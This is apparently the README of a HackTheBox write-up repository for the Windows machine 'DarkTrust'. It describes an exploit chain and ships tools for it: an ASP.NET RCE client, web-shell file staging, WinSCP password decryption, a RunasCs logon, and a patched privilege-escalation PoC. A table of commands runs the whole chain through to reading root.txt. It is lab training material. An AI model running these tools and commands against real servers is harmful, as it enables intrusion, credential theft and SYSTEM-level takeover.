# DarkTrust – HTB Writeup & Exploitation Tools

[![HTB](https://img.shields.io/badge/HackTheBox-Medium-blue.svg)](https://www.hackthebox.com/home/machines/profile/768648)
[![Windows](https://img.shields.io/badge/OS-Windows%20Server%202025-lightgrey.svg)](https://www.microsoft.com/en-us/windows-server)
[![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange.svg)](https://www.hackthebox.com/overview/ide730)

## 📚 Description

**DarkTrust** is a Windows Server 2025 (build 10.0.26100) machine on HackTheBox (Medium, 650 XP).  
Only two ports are exposed:

* `443/tcp` – IIS 10.0 + ASP.NET 4.0.30319 (TLS 1.3, cert `CN=DarkTrust`)  
* `3389/tcp` – RDP with NLA, domain `DARKTRUST`

The exploitation chain combines four independent vulnerabilities:

1. **NemesIIS (CVE‑2026‑142748)** – unauthenticated RCE in classic ASP.NET, via path traversal and `#ExternalSource` injection.  
2. **WinSCP credential leak** – reversible password stored in `WinSCP.ini` for the account `sarah@dc.darktrust.htb`.  
3. **RunasCs – type‑2 (INTERACTIVE) logon** – obtains an interactive token without opening an RDP session.  
4. **TrustFall (CVE‑2026‑88235)** – COM‑based CBS primitive that lets an interactive user trigger arbitrary file copies as `SYSTEM` via `TiWorker.exe`.

The write‑up is bundled in `HTB DarkTrust — Guide d'exploitation détaillé.md`; the scripts and binaries needed to reproduce the steps are in the `Ressources/` folder.

## 📦 Structure du dépôt

```
DarkTrust/
│
├─ guide.md                # Guide complet (recon, NemesIIS, TrustFall, checklist, etc.)
│
├─ Ressources/
│   ├─ daedalus_patched.exe          # PoC TrustFall patché (ignore le contrôle GetFileAttributesW)
│   ├─ RunasCs.exe                     # Logon interactif (RunasCs)
│   ├─ nemesis_run.py                  # Client NemesIIS avec SNI/Host “DarkTrust”
│   ├─ stage_file.py                   # Transfert de fichiers en base64 via le web shell
│   ├─ winscp_decrypt.py               # Déchiffrement du mot de passe WinSCP.ini
│   ├─ patch_daedalus.py               # Correctif local du PoC CVE‑2026‑88235
│   ├─ iis2shell.py                    # Bibliothèque de génération de payload NemesIIS
│   └─ Preuves/
│       └─ nmap_all.txt                # Scan TCP complet de la cible
│
└─ README.md                         # Ce fichier
```

## 🚀 Utilisation rapide

Tous les scripts s'exécutent depuis le dossier `Ressources/` (ou racine après clone).  
Les commandes suivantes supposent que vous êtes dans ce dossier.

| Étape | Commande |
|---|---|
| **Foothold** (NemesIIS) | `python3 nemesis_run.py --cmd "whoami" --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3` |
| **Flag utilisateur** | `python3 nemesis_run.py --cmd "type C:\\Users\\svc_web\\Desktop\\user.txt"` |
| **Déchiffrement WinSCP** | `python3 winscp_decrypt.py dc.darktrust.htb sarah <PASSWORD_HEX>` |
| **Logon interactif** | `python3 nemesis_run.py --cmd 'C:\\Users\\Public\\RunasCs.exe sarah <SARAH_PASSWORD> "cmd /c whoami /user" -d DARKTRUST -l 2 -t 60000'` |
| **TrustFall** | `python3 nemesis_run.py --cmd 'C:\\Users\\Public\\RunasCs.exe sarah <SARAH_PASSWORD> "cmd /c cd /d C:\\Users\\Public && C:\\Users\\Public\\daedalus.exe copy --src C:\\Users\\Administrator\\Desktop\\root.txt --dst C:\\Users\\Public\\rt.txt" -d DARKTRUST -l 2 -t 120000'` |
| **Flag root** | `python3 nemesis_run.py --cmd "type C:\\Users\\Public\\rt.txt"` |
| **Transfert de binaires** | `python3 stage_file.py <fichier_local> 'C:\\Users\\Public\\<nom>.exe'` |

> **Important** – Le serveur cible doit être joignable via le VPN `htb-vpn` avec l'ovpn `machines_us-3.ovpn` et l'interface `tun0` en MTU 1200. Toutes les requêtes HTTPS doivent inclure le SNI et l'en-tête `Host: DarkTrust` (voir le guide pour les détails).

## ⚙️ Prérequis

* VPN actif (`htb-vpn` / `machines_us-3.ovpn`) et interface `tun0` avec MTU 1200.  
* Python 3.8+ (standard library uniquement pour `nemesis_run.py`, `stage_file.py`, `winscp_decrypt.py`).  
* Les binaires `daedalus_patched.exe`, `RunasCs.exe`, `iis2shell.py` fournis dans `Ressources/`.  
* Une machine cible `10.129.207.80` avec les ports 443/3389 ouverts (comme décrit dans le write‑up).

## 🛡️ Notes de sécurité

* Ce dépôt est destiné aux laboratoires autorisés (HackTheBox, formation, recherche académique).  
* Aucun flag réel, aucun mot de passe en clair ni référence à “opencode” n'est publié.  
* Les exploits visent des vulnérabilités corrigées par Microsoft le 8 décembre 2026 ; appliquez les mises à jour sur vos propres environnements.

## 📜 Licence

Ce projet est sous licence **MIT** – voir le fichier `LICENSE` (ou ajoutez‑en un si vous en distribuez une).

---

*Écrit par **Awlaadu** – décembre 2026. Pour toute question ou contribution, ouvrez une issue sur GitHub.* 